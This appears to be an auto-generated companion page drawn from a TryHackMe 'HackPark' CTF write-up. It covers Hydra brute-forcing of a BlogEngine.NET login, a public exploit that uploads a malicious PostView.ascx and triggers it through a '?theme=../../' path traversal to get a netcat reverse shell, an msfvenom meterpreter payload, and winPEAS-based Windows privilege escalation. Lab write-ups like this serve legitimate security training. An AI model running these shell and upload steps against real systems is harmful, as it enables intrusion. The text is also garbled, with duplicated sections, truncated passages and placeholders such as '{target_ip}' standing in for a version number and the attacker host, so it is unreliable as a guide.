# HackPark

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-016CE5FBB5BE09D5`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: HackPark.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/HackPark.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Connect to our network and deploy this machine. Please be patient as this machine can take up to 5 minutes to boot! You can test if you are connected to our network, by going to our access page. Please note that this machine does not respond to ping (ICMP) and may take a few minutes to boot up. This room will cover brute-forcing an accounts credentials, handling public exploits, using the Metasploit framework and privilege escalation on Windows. Whats the name of the clown displayed on the homepage? PennyWise*

## Concept

Connect to our network and deploy this machine. Please be patient as this machine can take up to 5 minutes to boot! You can test if you are connected to our network, by going to our access page. Please note that this machine does not respond to ping (ICMP) and may take a few minutes to boot up. This room will cover brute-forcing an accounts credentials, handling public exploits, using the Metasploit framework and privilege escalation on Windows. Whats the name of the clown displayed on the homepage? PennyWise*

## Objective

Reproduce the documented solution for HackPark and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Using Hydra to brute-force a login
- Compromise the machine
- Windows Privilege Escalation
- Windows Privilege Escalation (command 2)

## Tools

nmap, burpsuite, curl, wget, netcat, python, file, hydra, radare2

## Phases

### exploitation: Using Hydra to brute-force a login

Hydra is a parallelized, fast and flexible login cracker. If you don't have Hydra installed or need a Linux machine to use it, you can deploy a powerful Kali Linux machine and control it in your browser! Brute-forcing can be trying every combination of a password. Dictionary-attack's are also a type of brute-forcing, where we iterating through a wordlist to obtain the password. We need to find a login page to attack and identify what type of request the form is making to the webserver. Typically

**Expected:** got to ip/login

http://{target_ip}/Account/login.aspx?ReturnURL=%2fadmin%2f

then inspect/network and see what HTTp method is, so enter an username and pass whatever a check is POST

or

┌──(kali㉿kali)-[~/alfred]
└─$ curl -s http://{target_ip}/Account/login.aspx?ReturnURL=/admin/ | grep "

using burpsuite and hydra

POST /Account/login.aspx?ReturnURL=%2fadmin%2f HTTP/1.1

Host: {target_ip}

User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8

Accept-Language: en-US,en;q=0.5

Accept-Encoding: gzip, deflate

Content-Type: application/x-www-form-urlencoded

Content-Length: 760

Origin: http://{target_ip}

Connection: close

Referer: http://{target_ip}/Account/login.aspx?ReturnURL=%2fadmin%2f

Upgrade-Insecure-Requests: 1

__VIEWSTATE=savs4w5xqq5WN1BwyyEabVd2wCjIHbtPaIzFXyl

### analysis: Compromise the machine

In this task, you will identify and execute a public exploit (from exploit-db.com) to get initial access on this Windows machine! Exploit-Database is a CVE (common vulnerability and exposures) archive of public exploits and corresponding vulnerable software, developed for the use of penetration testers and vulnerability researches. It is owned by Offensive Security (who are responsible for OSCP and Kali) Now you have logged into the website, are you able to identify the version of the BlogEngine

Documented artifact:
log in 

then click about

Your BlogEngine.NET Specification

    Version: {target_ip}
    Configuration: Single blog
    Trust level: Unrestricted
    Identity: IIS APPPOOL\Blog
    Blog provider: XmlBlogProvider
    Membership provider: XmlMembershipProvider
    Role provider: XmlRoleProvider

vulnerability blogengine {target_ip} (googling)

https://www.exploit-db.com/exploits/46353

Let’s follow the instructions:

    Start by modifying the script so that we report the correct value for IP and port.
    Rename your script as PostView.ascx
    Go to posts (http://{target_ip}/admin/#/content/posts) and click on “Welcome to HackPark” to edit this post
    From the edit bar on top of the post, click on the “File Manager” icon
    Click on the “+ UPLOAD” button and upload the PostView.ascx script
    Close the file manager and click on “Save”
    Now, open your listener (rlwrap nc -nlvp 1234)
    Go to http://{target_ip}/?theme=../../App_Data/files

Check your list

### privilege_escalation: Windows Privilege Escalation

In this task we will learn about the basics of Windows Privilege Escalation. First we will pivot from netcat to a meterpreter session and use this to enumerate the machine to identify potential vulnerabilities. We will then use this gathered information to exploit the system and become the Administrator. Our netcat session is a little unstable, so lets generate another reverse shell using msfvenom. If you don't know how to do this, I suggest completing the Metasploit room first! Tip: You can gen

Documented artifact:
meterpreter > ps

Process List
============

 PID   PPID  Name                  Arch  Session  User              Path
 ---   ----  ----                  ----  -------  ----              ----
 0     0     [System Process]
 4     0     System
 372   4     smss.exe
 480   2444  Message.exe
 484   2060  cmd.exe               x64   0        IIS APPPOOL\Blog  C:\Windows\System32\cmd.exe
 524   516   csrss.exe
 580   568   csrss.exe
 588   516   wininit.exe
 616   568   winlogon.exe
 676   588   services.exe
 684   588   lsass.exe
 740   676   svchost.exe
 784   676   svchost.exe
 860   616   dwm.exe
 872   676   svchost.exe
 900   676   svchost.exe
 960   676   svchost.exe
 976   676   svchost.exe
 1016  676   svchost.exe
 1032  676   msdtc.exe
 1104  484   conhost.exe           x64   0        IIS APPPOOL\Blog  C:\Windows\System32\conhost.exe
 1136  676   spoolsv.exe
 1164  676   amazon-ssm-agent.exe
 1244  676   svchost.exe
 1264  676   LiteAgent.exe
 1296  676   svch

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ mkdir hackpark           
                                                                                                                 
┌──(kali㉿kali)-[~/Downloads]
└─$ cd hackpark 
                                                                                                                 
┌──(kali㉿kali)-[~/Downloads/hackpark]
└─$ msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST={target_ip} LPORT=2345 -f exe -o revshell.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 381 (iteration=0)
x86/shikata_ga_nai chosen with final size 381
Payload size: 381 bytes
Final size of exe file: 73802 bytes
Saved as: revshell.exe
                                                                                                                 
┌──(kali
...
meterpreter > cd "c:\users"
meterpreter > ls
Listing: c:\users
=================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------

### privilege_escalation: Windows Privilege Escalation (command 2)

In this task we will learn about the basics of Windows Privilege Escalation. First we will pivot from netcat to a meterpreter session and use this to enumerate the machine to identify potential vulnerabilities. We will then use this gathered information to exploit the system and become the Administrator. Our netcat session is a little unstable, so lets generate another reverse shell using msfvenom. If you don't know how to do this, I suggest completing the Metasploit room first! Tip: You can gen

Documented artifact:
meterpreter > cd "c:\program files (x86)"
meterpreter > ls
Listing: c:\program files (x86)
===============================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
040777/rwxrwxrwx  0     dir   2013-08-22 11:39:30 -0400  Common Files
040777/rwxrwxrwx  4096  dir   2014-03-21 15:07:01 -0400  Internet Explorer
040777/rwxrwxrwx  0     dir   2013-08-22 11:39:30 -0400  Microsoft.NET
040777/rwxrwxrwx  8192  dir   2019-08-04 07:37:02 -0400  SystemScheduler
040777/rwxrwxrwx  0     dir   2019-08-06 17:12:04 -0400  Uninstall Information
040777/rwxrwxrwx  0     dir   2013-08-22 11:39:33 -0400  Windows Mail
040777/rwxrwxrwx  0     dir   2013-08-22 11:39:30 -0400  Windows NT
040777/rwxrwxrwx  0     dir   2013-08-22 11:39:30 -0400  WindowsPowerShell
100666/rw-rw-rw-  174   fil   2013-08-22 11:37:57 -0400  desktop.ini

meterpreter > cd SystemScheduler
meterpreter > ls
Listing: c:\program files (x

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ mkdir hackpark           
                                                                                                                 
┌──(kali㉿kali)-[~/Downloads]
└─$ cd hackpark 
                                                                                                                 
┌──(kali㉿kali)-[~/Downloads/hackpark]
└─$ msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST={target_ip} LPORT=2345 -f exe -o revshell.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 381 (iteration=0)
x86/shikata_ga_nai chosen with final size 381
Payload size: 381 bytes
Final size of exe file: 73802 bytes
Saved as: revshell.exe
                                                                                                                 
┌──(kali
...
meterpreter > cd "c:\users"
meterpreter > ls
Listing: c:\users
=================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------

### privilege_escalation: Privilege Escalation Without Metasploit

In this task we will escalate our privileges without the use of meterpreter/metasploit! Firstly, we will pivot from our netcat session that we have established, to a more stable reverse shell. Once we have established this we will use winPEAS to enumerate the system for potential vulnerabilities, before using this information to escalate to Administrator. Now we can generate a more stable shell using msfvenom, instead of using a meterpreter, This time let's set our payload to windows/shell_rever

**Expected:** ┌──(kali㉿kali)-[~]
└─$ locate winpeas  
                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ locate winPEAS
/home/kali/Downloads/Enterprise/winPEASany_ofs.exe
/home/kali/Downloads/steel_mountain/winPEASany_ofs.exe
/usr/share/powershell-empire/empire/server/data/module_source/privesc/Invoke-winPEAS.ps1
/usr/share/powershell-empire/empire/server/modules/powershell/privesc/winPEAS.yaml
                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ cd /home/kali/Downloads/hackpark 
                                                                                                                 
┌──(kali㉿kali)-[~/Downloads/hackpark]
└─$ wget https://raw.githubusercontent.com/carlospolop/privilege-escalation-awesome-scripts-suite/master/winPEAS/winPEASbat/winPEAS.bat
--2022-09-27 14:33:26--  https://raw.githubusercontent.com/carlospolop/

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `HackPark.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/HackPark.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
